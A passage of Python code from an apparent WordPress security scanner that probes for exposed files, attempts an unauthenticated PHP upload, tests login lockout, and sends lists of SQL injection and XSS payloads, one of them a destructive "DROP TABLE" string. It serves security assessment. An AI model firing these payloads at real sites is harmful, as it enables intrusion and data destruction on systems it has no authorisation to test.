                'description': 'WordPress signup page',
                'severity': 'MEDIUM',
                'example': 'http://example.com/wp-signup.php'
            },
            {
                'name': 'Debug Log Exposure',
                'url': '/wp-content/debug.log',
                'description': 'PHP debug log',
                'severity': 'HIGH',
                'example': 'http://example.com/wp-content/debug.log'
            },
            {
                'name': 'Error Log Exposure',
                'url': '/error_log',
                'description': 'PHP error log',
                'severity': 'HIGH',
                'example': 'http://example.com/error_log'
            },
            {
                'name': 'PHP Info Exposure',
                'url': '/info.php',
                'description': 'PHP info page',
                'severity': 'HIGH',
                'example': 'http://example.com/info.php'
            },
            {
                'name': 'PHP Info Exposure 2',
                'url': '/phpinfo.php',
                'description': 'PHP info page',
                'severity': 'HIGH',
                'example': 'http://example.com/phpinfo.php'
            },
            {
                'name': 'Test File Exposure',
                'url': '/test.php',
                'description': 'Test PHP file',
                'severity': 'MEDIUM',
                'example': 'http://example.com/test.php'
            }
        ]
        
        vulnerabilities_found = []
        
        for vuln in common_vulns:
            vuln_url = self.base_url + vuln['url']
            
            response = self.send_request(vuln_url)
            
            if response and response.status_code == 200:
                # Check content for specific indicators
                content = response.text
                
                if 'wp-config.php' in vuln['url']:
                    if 'DB_NAME' in content or 'database' in content.lower():
                        self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                        f"Severity: {vuln['severity']} - Contains database credentials!")
                        vulnerabilities_found.append((vuln['name'], vuln['severity']))
                
                elif 'debug.log' in vuln['url'] or 'error_log' in vuln['url']:
                    if 'PHP' in content or 'error' in content.lower():
                        self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                        f"Severity: {vuln['severity']} - Contains error logs!")
                        vulnerabilities_found.append((vuln['name'], vuln['severity']))
                
                elif 'info.php' in vuln['url'] or 'phpinfo' in vuln['url']:
                    if 'phpinfo()' in content or 'PHP Version' in content:
                        self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                        f"Severity: {vuln['severity']} - PHP info exposed!")
                        vulnerabilities_found.append((vuln['name'], vuln['severity']))
                
                elif 'readme.html' in vuln['url']:
                    if 'WordPress' in content:
                        self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                        f"Severity: {vuln['severity']} - Version info exposed")
                        vulnerabilities_found.append((vuln['name'], vuln['severity']))
                
                elif 'install.php' in vuln['url']:
                    if 'WordPress' in content and 'install' in content.lower():
                        self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                        f"Severity: {vuln['severity']} - Installation page accessible!")
                        vulnerabilities_found.append((vuln['name'], vuln['severity']))
                
                else:
                    self.print_result("FAILED", f"{vuln['name']} found", vuln_url,
                                    f"Severity: {vuln['severity']}")
                    vulnerabilities_found.append((vuln['name'], vuln['severity']))
            
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"{vuln['name']} blocked (403)", vuln_url)
            elif response and response.status_code == 404:
                self.print_result("SUCCESS", f"{vuln['name']} not found (404)", vuln_url)
            elif response and response.status_code == 500:
                self.print_result("WARNING", f"{vuln['name']} returns 500 error", vuln_url)
            elif response:
                self.print_result("INFO", f"{vuln['name']} status {response.status_code}", vuln_url)
            else:
                self.print_result("SUCCESS", f"{vuln['name']} not accessible", vuln_url)
        
        # Summary
        if vulnerabilities_found:
            self.print_result("FAILED", f"Found {len(vulnerabilities_found)} common vulnerabilities",
                            "Immediate action required")
            
            critical_count = sum(1 for _, severity in vulnerabilities_found if severity == 'CRITICAL')
            high_count = sum(1 for _, severity in vulnerabilities_found if severity == 'HIGH')
            
            if critical_count > 0:
                self.print_result("FAILED", f"CRITICAL vulnerabilities: {critical_count}", 
                                "Fix immediately!")
            if high_count > 0:
                self.print_result("WARNING", f"HIGH severity vulnerabilities: {high_count}", 
                                "Fix as soon as possible")
            
            self.save_result("Common Vulnerabilities", f"Found {len(vulnerabilities_found)} vulnerabilities")
        else:
            self.print_result("SUCCESS", "No common vulnerabilities found", 
                            "Good security practices detected")

    def test_file_upload_vulnerability(self):
        """Test for file upload vulnerabilities"""
        self.print_test_header("File Upload Vulnerability Test")
        
        upload_paths = [
            ('/wp-admin/async-upload.php', 'Async upload endpoint'),
            ('/wp-admin/media-upload.php', 'Media upload endpoint'),
            ('/wp-content/uploads/', 'Uploads directory writable check')
        ]
        
        vulnerabilities_found = []
        
        for path, description in upload_paths:
            upload_url = self.base_url + path
            self.print_result("INFO", f"Testing {description}...", upload_url)
            
            response = self.send_request(upload_url)
            
            if response and response.status_code == 200:
                if 'upload' in response.text.lower() or 'media' in response.text.lower():
                    self.print_result("WARNING", f"Upload path accessible: {description}", upload_url)
                    
                    # Try to test actual upload if it's an upload endpoint
                    if 'async-upload.php' in path or 'media-upload.php' in path:
                        # Create a simple test file
                        test_content = b'<?php echo "test"; ?>'
                        files = {
                            'async-upload': ('test.php', test_content, 'application/x-php')
                        }
                        
                        upload_response = self.send_request(
                            upload_url,
                            files=files,
                            method='POST',
                            headers={'Content-Type': 'multipart/form-data'}
                        )
                        
                        if upload_response:
                            if upload_response.status_code == 200:
                                response_text = upload_response.text
                                
                                # Check for successful upload indicators
                                if 'success' in response_text.lower() or 'uploaded' in response_text.lower():
                                    self.print_result("FAILED", f"File upload possible without authentication", upload_url,
                                                    "CRITICAL: Unauthenticated file upload vulnerability!")
                                    vulnerabilities_found.append((path, "Unauthenticated upload"))
                                elif 'error' in response_text.lower():
                                    self.print_result("SUCCESS", f"Upload requires authentication", upload_url)
                                else:
                                    self.print_result("WARNING", f"Upload endpoint response unclear", upload_url,
                                                    f"Response: {response_text[:100]}")
                            elif upload_response.status_code == 403:
                                self.print_result("SUCCESS", f"Upload blocked (403)", upload_url)
                            elif upload_response.status_code == 500:
                                self.print_result("WARNING", f"Upload returns 500 error", upload_url)
                            else:
                                self.print_result("INFO", f"Upload status {upload_response.status_code}", upload_url)
                else:
                    self.print_result("SUCCESS", f"Upload path not directly accessible: {description}", upload_url)
            
            elif response and response.status_code == 403:
                self.print_result("SUCCESS", f"Upload path blocked (403): {description}", upload_url)
            elif response and response.status_code == 404:
                self.print_result("INFO", f"Upload path not found (404): {description}", upload_url)
            elif response and response.status_code == 500:
                self.print_result("WARNING", f"Upload path returns 500 error: {description}", upload_url)
            elif response:
                self.print_result("INFO", f"Upload path status {response.status_code}: {description}", upload_url)
            else:
                self.print_result("INFO", f"Could not access upload path: {description}", upload_url)
        
        # Summary
        if vulnerabilities_found:
            self.print_result("FAILED", f"Found {len(vulnerabilities_found)} file upload vulnerabilities",
                            "CRITICAL: Immediate action required")
            
            for path, issue in vulnerabilities_found:
                self.print_result("WARNING", f"Vulnerability: {issue}", self.base_url + path)
            
            self.save_result("File Upload Tests", f"Found {len(vulnerabilities_found)} vulnerabilities")
        else:
            self.print_result("SUCCESS", "No file upload vulnerabilities found",
                            "Upload functionality appears secure")

    def test_password_strength(self):
        """Test password strength policy"""
        self.print_test_header("Password Strength Policy Test")
        
        login_url = self.base_url + self.wp_paths['login']
        
        self.print_result("INFO", f"Checking password strength features at: {login_url}")
        
        response = self.send_request(login_url)
        
        if response:
            content = response.text
            
            # Check for password strength meter
            strength_indicators = [
                'password-strength',
                'pw-weak',
                'pw-strong',
                'indicator-hint',
                'strength-meter'
            ]
            
            found_indicators = []
            for indicator in strength_indicators:
                if indicator in content:
                    found_indicators.append(indicator)
            
            if found_indicators:
                self.print_result("SUCCESS", "Password strength meter detected", login_url,
                                f"Indicators: {', '.join(found_indicators)}")
            else:
                self.print_result("WARNING", "No password strength indicator found", login_url,
                                "Consider implementing password strength enforcement")
            
            # Check for password requirements
            requirement_indicators = [
                'must be at least',
                'strong password',
                'password requirements',
                'complex password',
                'minimum length',
                'uppercase letter',
                'lowercase letter',
                'number required',
                'special character'
            ]
            
            requirements_found = []
            for requirement in requirement_indicators:
                if requirement in content.lower():
                    requirements_found.append(requirement)
            
            if requirements_found:
                self.print_result("SUCCESS", "Password requirements enforced", login_url,
                                f"Requirements: {', '.join(requirements_found[:3])}")
            else:
                self.print_result("WARNING", "No password requirements found", login_url,
                                "Consider enforcing strong password policies")
            
            # Check for two-factor authentication
            twofa_indicators = [
                'two-factor',
                '2fa',
                'two factor',
                'authenticator',
                'google authenticator'
            ]
            
            twofa_found = False
            for indicator in twofa_indicators:
                if indicator in content.lower():
                    twofa_found = True
                    break
            
            if twofa_found:
                self.print_result("SUCCESS", "Two-factor authentication mentioned", login_url)
            else:
                self.print_result("INFO", "No two-factor authentication mentioned", login_url,
                                "Consider implementing 2FA for better security")
        
        else:
            self.print_result("FAILED", "Could not access login page for password strength test", login_url)

    def test_login_limits(self):
        """Test for login attempt limitations"""
        self.print_test_header("Login Attempt Limitation Test")
        
        login_url = self.base_url + self.wp_paths['login']
        
        self.print_result("INFO", f"Testing login attempt limits at: {login_url}")
        
        # Try multiple failed logins
        test_credentials = [
            ('testuser1_' + str(random.randint(1000, 9999)), 'wrongpass1'),
            ('testuser2_' + str(random.randint(1000, 9999)), 'wrongpass2'),
            ('testuser3_' + str(random.randint(1000, 9999)), 'wrongpass3'),
            ('testuser4_' + str(random.randint(1000, 9999)), 'wrongpass4'),
            ('testuser5_' + str(random.randint(1000, 9999)), 'wrongpass5'),
            ('testuser6_' + str(random.randint(1000, 9999)), 'wrongpass6'),
            ('testuser7_' + str(random.randint(1000, 9999)), 'wrongpass7'),
            ('testuser8_' + str(random.randint(1000, 9999)), 'wrongpass8'),
            ('testuser9_' + str(random.randint(1000, 9999)), 'wrongpass9'),
            ('testuser10_' + str(random.randint(1000, 9999)), 'wrongpass10')
        ]
        
        rate_limit_detected = False
        responses = []
        
        for i, (user, pwd) in enumerate(test_credentials):
            self.print_result("INFO", f"Attempt {i+1}/10: Testing with user {user}")
            
            login_data = {
                'log': user,
                'pwd': pwd,
                'wp-submit': 'Log In',
                'redirect_to': self.base_url + self.wp_paths['admin'],
                'testcookie': '1'
            }
            
            response = self.send_request(login_url, data=login_data, method='POST')
            responses.append(response)
            
            if response:
                response_text = response.text.lower()
                
                # Check for rate limiting messages
                rate_limit_messages = [
                    'too many times',
                    'locked',
                    'blocked',
                    'try again later',
                    'rate limit',
                    'temporarily blocked'
                ]
                
                for message in rate_limit_messages:
                    if message in response_text:
                        rate_limit_detected = True
                        self.print_result("SUCCESS", f"Login attempt limitation detected (after {i+1} attempts)", 
                                        login_url, f"Message: '{message}' found")
                        break
                
                if rate_limit_detected:
                    break
            
            # Small delay between attempts
            if i < len(test_credentials) - 1:
                time.sleep(0.5)
        
        if not rate_limit_detected:
            self.print_result("WARNING", "No login attempt limitation detected", login_url,
                            "Brute force protection may be weak - Consider implementing rate limiting")
        
        # Check for CAPTCHA
        captcha_response = self.send_request(login_url)
        if captcha_response:
            captcha_indicators = [
                'captcha',
                'recaptcha',
                'h-captcha',
                'security question',
                'verification code'
            ]
            
            captcha_found = False
            for indicator in captcha_indicators:
                if indicator in captcha_response.text.lower():
                    captcha_found = True
                    break
            
            if captcha_found:
                self.print_result("SUCCESS", "CAPTCHA protection detected", login_url)
            else:
                self.print_result("INFO", "No CAPTCHA protection detected", login_url,
                                "Consider adding CAPTCHA for login protection")

    def test_ssl_https(self):
        """Test SSL/HTTPS configuration"""
        self.print_test_header("SSL/HTTPS Configuration Test")
        
        # Check if site uses HTTPS
        is_https = self.base_url.startswith('https://')
        
        if is_https:
            self.print_result("SUCCESS", "Site uses HTTPS", self.base_url)
            
            # Test SSL certificate
            try:
                # Extract domain from URL
                from urllib.parse import urlparse
                parsed = urlparse(self.base_url)
                domain = parsed.netloc
                
                # Create SSL context
                context = ssl.create_default_context()
                
                # Try to establish SSL connection
                with socket.create_connection((domain, 443), timeout=10) as sock:
                    with context.wrap_socket(sock, server_hostname=domain) as ssock:
                        cert = ssock.getpeercert()
                        
                        # Check certificate validity
                        import datetime
                        not_after = datetime.datetime.strptime(cert['notAfter'], '%b %d %H:%M:%S %Y %Z')
                        not_before = datetime.datetime.strptime(cert['notBefore'], '%b %d %H:%M:%S %Y %Z')
                        now = datetime.datetime.now()
                        
                        if now < not_before:
                            self.print_result("FAILED", "SSL certificate not yet valid", self.base_url,
                                            f"Valid from: {not_before}")
                        elif now > not_after:
                            self.print_result("FAILED", "SSL certificate expired", self.base_url,
                                            f"Expired: {not_after}")
                        else:
                            days_left = (not_after - now).days
                            self.print_result("SUCCESS", "SSL certificate is valid", self.base_url,
                                            f"Expires in: {days_left} days")
                
                # Check for mixed content
                response = self.send_request(self.base_url)
                if response:
                    if 'http://' in response.text:
                        http_links = re.findall(r'src="http://|href="http://', response.text)
                        if http_links:
                            self.print_result("WARNING", "Mixed content detected (HTTP resources on HTTPS page)", 
                                            self.base_url, f"Found {len(http_links)} HTTP links")
                    else:
                        self.print_result("SUCCESS", "No mixed content detected", self.base_url)
                
                # Check for HSTS header
                hsts_response = self.send_request(self.base_url)
                if hsts_response:
                    headers = hsts_response.headers
                    if 'Strict-Transport-Security' in headers:
                        hsts_value = headers['Strict-Transport-Security']
                        self.print_result("SUCCESS", f"HSTS header present: {hsts_value}", self.base_url)
                    else:
                        self.print_result("WARNING", "HSTS header missing", self.base_url,
                                        "Consider implementing HSTS for better security")
            
            except ssl.SSLError as e:
                self.print_result("FAILED", f"SSL error: {str(e)[:50]}", self.base_url)
            except socket.timeout:
                self.print_result("FAILED", "SSL connection timeout", self.base_url)
            except Exception as e:
                self.print_result("WARNING", f"Could not fully test SSL: {str(e)[:50]}", self.base_url)
        
        else:
            self.print_result("WARNING", "Site not using HTTPS", self.base_url,
                            "CRITICAL: Implement SSL/TLS immediately")
            
            # Check if HTTPS redirect exists
            https_url = self.base_url.replace('http://', 'https://')
            https_response = self.send_request(https_url)
            
            if https_response and https_response.status_code == 200:
                self.print_result("INFO", "HTTPS version of site exists", https_url,
                                "Consider redirecting HTTP to HTTPS")
            else:
                self.print_result("INFO", "HTTPS version not accessible", https_url)

    def test_cookie_security(self):
        """Test cookie security settings"""
        self.print_test_header("Cookie Security Test")
        
        login_url = self.base_url + self.wp_paths['login']
        
        self.print_result("INFO", f"Testing cookie security at: {login_url}")
        
        response = self.send_request(login_url)
        
        if response:
            cookies = response.cookies
            headers = response.headers
            
            # Check Set-Cookie headers
            if 'Set-Cookie' in headers:
                set_cookie_header = headers.get('Set-Cookie', '')
                
                security_flags = {
                    'HttpOnly': 'Protects against XSS',
                    'Secure': 'Only sent over HTTPS',
                    'SameSite': 'CSRF protection'
                }
                
                for flag, description in security_flags.items():
                    if flag in set_cookie_header:
                        self.print_result("SUCCESS", f"Cookie {flag} flag set", login_url, description)
                    else:
                        if flag == 'Secure' and not self.base_url.startswith('https://'):
                            self.print_result("INFO", f"Cookie {flag} flag not set (site not HTTPS)", login_url)
                        else:
                            self.print_result("WARNING", f"Cookie {flag} flag missing", login_url, description)
            else:
                self.print_result("INFO", "No Set-Cookie header in login response", login_url)
            
            # Check for session cookies
            session_cookies = [cookie for cookie in cookies if 'session' in cookie.name.lower() or 'wordpress' in cookie.name.lower()]
            
            if session_cookies:
                self.print_result("INFO", f"Found {len(session_cookies)} session-related cookies", login_url)
                
                for cookie in session_cookies[:3]:
                    cookie_info = f"Name: {cookie.name}, Secure: {cookie.secure}, HttpOnly: {getattr(cookie, 'has_nonstandard_attr', lambda x: False)('HttpOnly')}"
                    self.print_result("INFO", f"Cookie: {cookie_info}", login_url)
            else:
                self.print_result("INFO", "No session cookies found", login_url)
        
        else:
            self.print_result("FAILED", "Could not access login page for cookie test", login_url)

    def detect_plugins_themes(self):
        """Detect installed plugins and themes"""
        self.print_test_header("Plugin & Theme Detection")
        
        # Common plugin paths to check
        common_plugins = [
            ('/wp-content/plugins/contact-form-7/', 'Contact Form 7'),
            ('/wp-content/plugins/yoast-seo/', 'Yoast SEO'),
            ('/wp-content/plugins/akismet/', 'Akismet'),
            ('/wp-content/plugins/wordfence/', 'Wordfence'),
            ('/wp-content/plugins/woocommerce/', 'WooCommerce'),
            ('/wp-content/plugins/elementor/', 'Elementor'),
            ('/wp-content/plugins/jetpack/', 'Jetpack'),
            ('/wp-content/plugins/all-in-one-seo-pack/', 'All in One SEO'),
            ('/wp-content/plugins/google-site-kit/', 'Google Site Kit'),
            ('/wp-content/plugins/updraftplus/', 'UpdraftPlus'),
            ('/wp-content/plugins/wpforms/', 'WPForms'),
            ('/wp-content/plugins/gravityforms/', 'Gravity Forms'),
            ('/wp-content/plugins/advanced-custom-fields/', 'ACF'),
            ('/wp-content/plugins/security-ninja/', 'Security Ninja'),
            ('/wp-content/plugins/sucuri-scanner/', 'Sucuri Scanner')
        ]
        
        detected_plugins = []
        
        for plugin_path, plugin_name in common_plugins:
            plugin_url = self.base_url + plugin_path
            response = self.send_request(plugin_url)
            
            if response and (response.status_code == 200 or response.status_code == 403):
                detected_plugins.append(plugin_name)
                self.print_result("INFO", f"Plugin detected: {plugin_name}", plugin_url)
        
        # Try to detect from page source
        response = self.send_request(self.base_url)
        if response:
            content = response.text
            
            # Look for plugin URLs in source
            plugin_patterns = [
                r'/wp-content/plugins/([^/]+)/',
                r'plugins/([^/]+)/',
                r'wp-content/plugins/([^/]+)\.(js|css)',
                r'wp-content/plugins/([^/]+)/',
                r'plugin_dir_url.*?([^/]+)',
                r'plugin-name.*?([^/]+)'
            ]
            
            for pattern in plugin_patterns:
                matches = re.findall(pattern, content, re.IGNORECASE)
                for match in matches:
                    if isinstance(match, tuple):
                        plugin_name = match[0]
                    else:
                        plugin_name = match
                    
                    # Clean up plugin name
                    plugin_name = plugin_name.strip('"\'/')
                    if plugin_name and len(plugin_name) > 2 and plugin_name.lower() not in ['plugins', 'wp-content']:
                        if plugin_name not in detected_plugins:
                            detected_plugins.append(plugin_name)
        
        # Detect themes
        common_themes = [
            ('/wp-content/themes/twentytwentyfour/', 'Twenty Twenty-Four'),
            ('/wp-content/themes/twentytwentythree/', 'Twenty Twenty-Three'),
            ('/wp-content/themes/twentytwentytwo/', 'Twenty Twenty-Two'),
            ('/wp-content/themes/twentytwentyone/', 'Twenty Twenty-One'),
            ('/wp-content/themes/twentytwenty/', 'Twenty Twenty'),
            ('/wp-content/themes/twentynineteen/', 'Twenty Nineteen'),
            ('/wp-content/themes/twentyseventeen/', 'Twenty Seventeen'),
            ('/wp-content/themes/generatepress/', 'GeneratePress'),
            ('/wp-content/themes/astra/', 'Astra'),
            ('/wp-content/themes/oceanwp/', 'OceanWP'),
            ('/wp-content/themes/divi/', 'Divi'),
            ('/wp-content/themes/avada/', 'Avada')
        ]
        
        detected_themes = []
        
        for theme_path, theme_name in common_themes:
            theme_url = self.base_url + theme_path
            response = self.send_request(theme_url)
            
            if response and (response.status_code == 200 or response.status_code == 403):
                detected_themes.append(theme_name)
                self.print_result("INFO", f"Theme detected: {theme_name}", theme_url)
        
        # Look for theme in page source
        if response:
            theme_patterns = [
                r'/wp-content/themes/([^/]+)/',
                r'theme_dir_url.*?([^/]+)',
                r'theme-name.*?([^/]+)',
                r'template.*?([^/]+)',
                r'stylesheet.*?([^/]+)'
            ]
            
            for pattern in theme_patterns:
                matches = re.findall(pattern, content, re.IGNORECASE)
                for match in matches:
                    if isinstance(match, tuple):
                        theme_name = match[0]
                    else:
                        theme_name = match
                    
                    theme_name = theme_name.strip('"\'/')
                    if theme_name and len(theme_name) > 2 and theme_name.lower() not in ['themes', 'wp-content']:
                        if theme_name not in detected_themes:
                            detected_themes.append(theme_name)
        
        # Display results
        if detected_plugins:
            unique_plugins = list(set(detected_plugins))
            self.print_result("INFO", f"Detected {len(unique_plugins)} plugins", 
                            f"Plugins: {', '.join(unique_plugins[:10])}")
            
            # Save to results
            self.save_result("Plugin Detection", f"Plugins: {', '.join(unique_plugins)}")
            
            # Check for known vulnerable plugins
            self.check_vulnerable_plugins(unique_plugins)
        else:
            self.print_result("INFO", "No plugins detected or detection limited")
        
        if detected_themes:
            unique_themes = list(set(detected_themes))
            self.print_result("INFO", f"Detected {len(unique_themes)} themes", 
                            f"Themes: {', '.join(unique_themes[:5])}")
            self.save_result("Theme Detection", f"Themes: {', '.join(unique_themes)}")
        else:
            self.print_result("INFO", "No themes detected or detection limited")

    def check_vulnerable_plugins(self, plugins):
        """Check for known vulnerable plugins"""
        vulnerable_plugins_db = {
            'wordfence': ['< 7.10.0', 'Multiple vulnerabilities'],
            'elementor': ['< 3.18.0', 'XSS vulnerability'],
            'woocommerce': ['< 8.4.0', 'Security updates'],
            'contact-form-7': ['< 5.8.0', 'Security fixes'],
            'akismet': ['< 5.3.0', 'Security updates'],
            'jetpack': ['< 12.8.0', 'Multiple issues'],
            'all-in-one-seo-pack': ['< 4.5.0', 'Security fixes'],
            'updraftplus': ['< 1.23.10', 'Vulnerability'],
            'wpforms': ['< 1.8.5', 'Security update'],
            'gravityforms': ['< 2.7.12', 'Security fixes']
        }
        
        vulnerable_found = []
        
        for plugin in plugins:
            plugin_lower = plugin.lower()
            for vuln_plugin, info in vulnerable_plugins_db.items():
                if vuln_plugin in plugin_lower:
                    vulnerable_found.append((plugin, info[0], info[1]))
                    self.print_result("WARNING", f"Potentially vulnerable plugin: {plugin}", 
                                    f"Affected versions: {info[0]}", f"Issue: {info[1]}")
                    break
        
        if vulnerable_found:
            self.save_result("Plugin Vulns", f"Potentially vulnerable plugins: {len(vulnerable_found)}")
        else:
            self.print_result("SUCCESS", "No known vulnerable plugins detected", 
                            "All detected plugins appear to be safe")

    def test_sql_injection(self):
        """Test for SQL injection vulnerabilities"""
        self.print_test_header("SQL Injection Tests")
        
        # Test in various parameters
        test_params = [
            ("' OR '1'='1", "Basic SQL injection"),
            ("' OR 1=1--", "SQL comment bypass"),
            ("' UNION SELECT null--", "UNION based"),
            ("' AND SLEEP(5)--", "Time-based blind"),
            ("' OR IF(1=1,SLEEP(5),0)--", "Conditional time-based"),
            ("' OR 'a'='a", "Always true condition"),
            ("'; DROP TABLE users--", "Destructive SQL"),
            ("' OR EXISTS(SELECT * FROM users)--", "Existence check"),
            ("' OR ASCII(SUBSTRING((SELECT @@version),1,1))>0--", "Version extraction"),
            ("' OR 1=1#", "Hash comment bypass")
        ]
        
        # Test URLs with parameters
        test_urls = [
            (self.base_url + "/?s=", "Search parameter"),
            (self.base_url + "/?cat=", "Category parameter"),
            (self.base_url + "/?tag=", "Tag parameter"),
            (self.base_url + "/?author=", "Author parameter"),
            (self.base_url + "/?p=", "Post parameter"),
            (self.base_url + "/page/?id=", "Page ID parameter"),
            (self.base_url + "/?post_type=", "Post type parameter")
        ]
        
        vulnerabilities_found = []
        
        for url, param_desc in test_urls:
            self.print_result("INFO", f"Testing {param_desc}...", url)
            
            for payload, payload_desc in test_params:
                test_url = url + urllib.parse.quote(payload)
                response = self.send_request(test_url)
                
                if response:
                    # Check for SQL error messages
                    sql_errors = [
                        'SQL syntax',
                        'mysql_fetch',
                        'mysql_query',
                        'mysqli_fetch',
                        'pg_exec',
                        'PostgreSQL',
                        'ORA-',
                        'Microsoft OLE DB',
                        'Unclosed quotation mark',
                        'syntax error',
                        'SQLite',
                        'Warning: mysql',
                        'You have an error in your SQL'
                    ]
                    
                    for error in sql_errors:
                        if error.lower() in response.text.lower():
                            vulnerabilities_found.append((url, payload_desc))
                            self.print_result("FAILED", f"SQL injection vulnerability found in {param_desc}", 
                                            test_url, f"Payload: {payload_desc}", f"Error: {error}")
                            break
                    
                    # Check for time delays (time-based blind SQLi)
                    if 'SLEEP' in payload or 'WAITFOR' in payload:
                        # Note: This is a basic check, actual time-based detection needs timing
                        if response.elapsed.total_seconds() > 4:
                            vulnerabilities_found.append((url, "Time-based blind"))
                            self.print_result("WARNING", f"Possible time-based SQL injection in {param_desc}", 
                                            test_url, f"Response time: {response.elapsed.total_seconds():.2f}s")
        
        if vulnerabilities_found:
            self.print_result("FAILED", f"Found {len(vulnerabilities_found)} potential SQL injection vulnerabilities",
                            "CRITICAL: Immediate remediation required")
            self.save_result("SQL Injection Tests", f"Vulnerabilities found: {len(vulnerabilities_found)}")
        else:
            self.print_result("SUCCESS", "No SQL injection vulnerabilities detected",
                            "Good input validation practices")

    def test_xss_vulnerabilities(self):
        """Test for Cross-Site Scripting vulnerabilities"""
        self.print_test_header("XSS Vulnerability Tests")
        
        xss_payloads = [
            ('<script>alert("XSS")</script>', 'Basic script tag'),
            ('"><script>alert("XSS")</script>', 'Breaking out of attribute'),
            ('javascript:alert("XSS")', 'JavaScript protocol'),
            ('onload=alert("XSS")', 'Event handler'),
            ('<img src=x onerror=alert("XSS")>', 'Image error handler'),
            ('<svg onload=alert("XSS")>', 'SVG XSS'),
            ('<body onload=alert("XSS")>', 'Body tag'),
            ('<iframe src="javascript:alert(\'XSS\')">', 'Iframe XSS'),
            ('<input onfocus=alert("XSS") autofocus>', 'Input autofocus'),
            ('<details ontoggle=alert("XSS")>', 'Details tag')
        ]
        
        test_urls = [
            (self.base_url + "/?s=", "Search parameter"),
            (self.base_url + "/?q=", "Query parameter"),
            (self.base_url + "/?search=", "Search field"),
            (self.base_url + "/wp-comments-post.php", "Comment submission"),
            (self.base_url + "/?redirect_to=", "Redirect parameter")
        ]
        
        vulnerabilities_found = []
        
        for url, param_desc in test_urls:
            self.print_result("INFO", f"Testing {param_desc} for XSS...", url)
            
            for payload, payload_desc in xss_payloads:
                test_url = url + urllib.parse.quote(payload)
                response = self.send_request(test_url)
                
                if response:
                    # Check if payload is reflected in response
                    if payload in response.text:
                        vulnerabilities_found.append((url, payload_desc))
                        self.print_result("FAILED", f"Reflected XSS found in {param_desc}", 
                                        test_url, f"Payload: {payload_desc}")
                        break
                    
                    # Check for encoded payload reflection
                    encoded_payload = urllib.parse.quote(payload)
                    if encoded_payload in response.text and len(encoded_payload) > 10:
                        vulnerabilities_found.append((url, f"Encoded {payload_desc}"))
                        self.print_result("WARNING", f"Possible encoded XSS in {param_desc}", 
                                        test_url, f"Payload: {payload_desc}")
        
        if vulnerabilities_found:
            self.print_result("FAILED", f"Found {len(vulnerabilities_found)} potential XSS vulnerabilities",
                            "Immediate remediation required")
            self.save_result("XSS Tests", f"Vulnerabilities found: {len(vulnerabilities_found)}")
        else:
            self.print_result("SUCCESS", "No XSS vulnerabilities detected",
                            "Good output encoding practices")

    def save_result(self, category, result):
        """Save result to category"""
        with self.lock:
            if category not in self.results:
                self.results[category] = []
            
            timestamp = datetime.now().strftime("%H:%M:%S")
            self.results[category].append(f"[{timestamp}] {result}")

    def generate_report(self):
        """Generate comprehensive security report"""
        self.print_test_header("Generating Security Report")
        
        stats = self.results["Test Statistics"]
        total_tests = stats["total_tests"]
        
        if total_tests == 0:
            self.print_result("INFO", "No tests have been run yet")
            return
        
        # Calculate security score
        passed = stats["passed"]
        failed = stats["failed"]
        warnings = stats["warnings"]
        
        if total_tests > 0:
            security_score = (passed / total_tests) * 100
            self.results["Security Score"] = round(security_score, 2)
        
        # Display comprehensive summary
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║{'COMPREHENSIVE SECURITY ASSESSMENT REPORT':^70}║")
        print(f"║{'Created by: @silent_mimi':^70}║")
        print(f"║{'Telegram: @silent_mimi':^70}║")
        print(f"╠{'═' * 70}╣")
        
        # Test statistics
        print(f"║ {Fore.GREEN}✓ Passed: {passed:4d} tests{Fore.CYAN}{' ' * (55 - len(str(passed)))} ║")
        print(f"║ {Fore.YELLOW}⚠ Warnings: {warnings:4d} tests{Fore.CYAN}{' ' * (53 - len(str(warnings)))} ║")
        print(f"║ {Fore.RED}✗ Failed: {failed:4d} tests{Fore.CYAN}{' ' * (55 - len(str(failed)))} ║")
        print(f"║ {Fore.WHITE}Total: {total_tests:4d} tests{Fore.CYAN}{' ' * (57 - len(str(total_tests)))} ║")
        
        if total_tests > 0:
            print(f"╠{'═' * 70}╣")
            print(f"║ {Fore.CYAN}Security Score: {security_score:6.1f}%{Fore.CYAN}{' ' * 51} ║")
            
            # Security rating
            if security_score >= 90:
                rating = f"{Fore.GREEN}EXCELLENT"
                advice = "Excellent security posture!"
            elif security_score >= 75:
                rating = f"{Fore.GREEN}GOOD"
                advice = "Good security - minor improvements needed"
            elif security_score >= 60:
                rating = f"{Fore.YELLOW}FAIR"
                advice = "Moderate security - needs attention"
            elif security_score >= 40:
                rating = f"{Fore.YELLOW}POOR"
                advice = "Poor security - significant improvements needed"
            else:
                rating = f"{Fore.RED}CRITICAL"
                advice = "CRITICAL - Immediate action required!"
            
            print(f"║ {Fore.CYAN}Security Rating: {rating}{Style.RESET_ALL}{Fore.CYAN}{' ' * (50 - len(rating))} ║")
            print(f"║ {Fore.WHITE}{advice}{Fore.CYAN}{' ' * (68 - len(advice))} ║")
        
        print(f"╚{'═' * 70}╝{Style.RESET_ALL}")
        
        # Show critical findings
        self.show_critical_findings()
        
        # Generate detailed reports
        self.generate_text_report()
        self.generate_html_report()
        
        print(f"\n{Fore.GREEN}[+] Reports generated successfully!{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Check the 'wp_security_results/reports/' directory{Style.RESET_ALL}")

    def show_critical_findings(self):
        """Display critical security findings"""
        critical_categories = [
            "Found Credentials",
            "Common Vulnerabilities",
            "Directory Listing",
            "SQL Injection Tests",
            "XSS Tests",
            "File Upload Tests"
        ]
        
        critical_findings = []
        
        for category in critical_categories:
            items = self.results.get(category, [])
            if items:
                for item in items:
                    item_str = str(item).lower()
                    if any(keyword in item_str for keyword in 
                          ['critical', 'vulnerability', 'exposed', 'accessible', 
                           'valid credentials', 'injection', 'xss', 'upload']):
                        critical_findings.append((category, item))
        
        if critical_findings:
            print(f"\n{Fore.RED}╔{'═' * 70}╗")
            print(f"║{'CRITICAL SECURITY FINDINGS':^70}║")
            print(f"╠{'═' * 70}╣{Style.RESET_ALL}")
            
            for i, (category, finding) in enumerate(critical_findings[:15]):
                finding_text = str(finding)
                if len(finding_text) > 65:
                    finding_text = finding_text[:62] + "..."
                
